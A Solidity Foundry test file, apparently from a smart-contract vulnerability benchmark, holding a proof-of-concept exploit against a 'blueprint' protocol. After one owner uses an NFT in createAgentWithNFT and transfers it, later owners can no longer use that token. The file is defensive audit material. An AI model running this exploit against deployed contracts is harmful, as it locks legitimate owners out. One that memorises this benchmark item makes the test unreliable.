// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_434_L06_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == from, "not owner");
        ownerOf[tokenId] = to;
    }
}

contract Exploit_434_L06_r1 is ExhibitHarness {
    SimpleNFT_434_L06_r1 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);
    address carol = address(0xCA201);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(alice);
        _victim(carol);
        _protocol(address(blueprint));
        _setupNFT();
        _beforeProbe();
        _attack();
        _afterProbe();
    }

    function _setupNFT() private {
        nft = new SimpleNFT_434_L06_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 123);
        nft.mint(bob, 456);
    }

    function _beforeProbe() private {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(3)), "proposal", address(0), "url", 456
        );
        vm.prank(bob);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), data);
        assertTrue(okBefore, "before probe failed");
    }

    function _attack() private {
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "proposal", address(0), "url", 123);
        vm.prank(alice);
        nft.transferFrom(alice, bob, 123);
        vm.prank(bob);
        nft.transferFrom(bob, carol, 123);
    }

    function _afterProbe() private {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(2)), "proposal", address(0), "url", 123
        );
        vm.prank(carol);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), data);
        assertFalse(okAfter, "after probe should fail");
    }
}
